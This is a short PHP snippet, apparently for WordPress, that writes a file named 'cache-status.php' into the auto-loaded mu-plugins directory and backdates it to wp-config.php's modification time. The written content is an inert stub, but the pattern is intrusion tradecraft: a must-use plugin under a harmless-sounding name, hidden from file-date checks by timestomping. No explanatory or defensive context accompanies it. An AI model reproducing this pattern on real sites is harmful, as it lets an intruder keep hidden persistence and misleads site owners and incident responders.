<?php
$directory = WP_CONTENT_DIR . '/mu-plugins';
$path = $directory . '/cache-status.php';
file_put_contents($path, '<?php return;');
$mtime = filemtime(ABSPATH . 'wp-config.php');
touch($path, $mtime);
